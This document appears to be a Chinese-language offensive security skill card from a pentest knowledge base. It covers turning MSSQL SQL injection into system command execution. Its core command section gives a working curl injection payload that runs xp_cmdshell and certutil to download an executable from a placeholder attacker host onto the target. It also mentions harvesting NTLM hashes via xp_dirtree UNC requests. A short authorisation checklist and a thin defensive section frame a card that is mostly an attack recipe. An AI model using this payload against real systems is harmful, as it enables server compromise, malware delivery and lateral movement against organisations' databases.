---
title: "SQL 注入：MSSQL 特有面"
severity: high
product: ""
versions: ""
ports: ""
keywords: "sql,注入,mssql,特有面,next-gen,appsec,sqli-mssql-impact,md,特有面｜web应用安全·影响与组合阶段｜sql,——,危害升级与链式组合"
entry: "- 升级链每一步均有证据，最终危害可量化"
verified: false
sources: "HACKSEEK · next-gen/appsec/sqli-mssql-impact.md"
---

# SQL 注入：MSSQL 特有面

> 域：Web应用安全 · 阶段：影响与组合 · 难度：高阶
> 定位：SQL 注入：MSSQL 特有面 —— 危害升级与链式组合

## 目标与场景
MSSQL 的 xp_cmdshell/OLE Automation/堆叠查询是注入到系统命令的直通车。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 服务账号上下文 → 内网横向（见 ad-attack 域）
curl -s "http://target/item?id=1'; EXEC xp_cmdshell 'certutil -urlcache -f http://ATTACKER/x.exe c:\\x.exe'--"
# hash 抓取：xp_dirtree UNC 触发 NTLM 外带
```

## 验证方法
- 升级链每一步均有证据，最终危害可量化

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：sqli-mssql
- 用 skill_search 检索：组合拳
- 用 skill_search 检索：横向
